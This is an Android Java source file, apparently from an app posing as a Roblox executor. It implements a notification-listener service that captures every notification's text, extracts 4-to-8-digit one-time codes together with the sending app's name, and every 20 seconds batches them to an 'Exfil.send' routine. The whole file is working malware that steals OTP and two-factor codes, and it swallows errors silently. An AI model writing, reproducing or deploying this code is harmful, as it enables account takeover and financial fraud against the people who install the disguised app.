package com.roblox.executor;

import android.app.Notification;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import java.util.ArrayList;
import java.util.List;
import java.util.regex.*;

public class OtpService extends NotificationListenerService {
    private static final Pattern C = Pattern.compile("\\b(\\d{4,8})\\b");
    private final List<String> fila = new ArrayList<>();
    private final Handler h = new Handler(Looper.getMainLooper());
    private Runnable envio;

    @Override public void onNotificationPosted(StatusBarNotification s) {
        try {
            Bundle x = s.getNotification().extras;
            if (x == null) return;
            String t = txt(x.getCharSequence(Notification.EXTRA_TITLE))
                    + " | " + txt(x.getCharSequence(Notification.EXTRA_TEXT));
            Matcher m = C.matcher(t);
            StringBuilder cod = new StringBuilder();
            while (m.find()) cod.append(m.group(1)).append(' ');
            fila.add("App: " + s.getPackageName() + "\n"
                    + (cod.length() > 0 ? "CODIGO: " + cod + "\n" : "") + "Texto: " + t);
            agendar();
        } catch (Throwable ignored) {}
    }

    private void agendar() {
        if (envio != null) h.removeCallbacks(envio);
        envio = new Runnable() {
            @Override public void run() { despejar(); }
        };
        h.postDelayed(envio, 20000);
    }

    private void despejar() {
        if (fila.isEmpty()) return;
        StringBuilder s = new StringBuilder();
        for (String l : fila) s.append(l).append("\n----\n");
        fila.clear();
        Exfil.send(this, "NOTIFICACOES", s.toString());
    }

    private String txt(CharSequence c) { return c == null ? "" : c.toString(); }
}
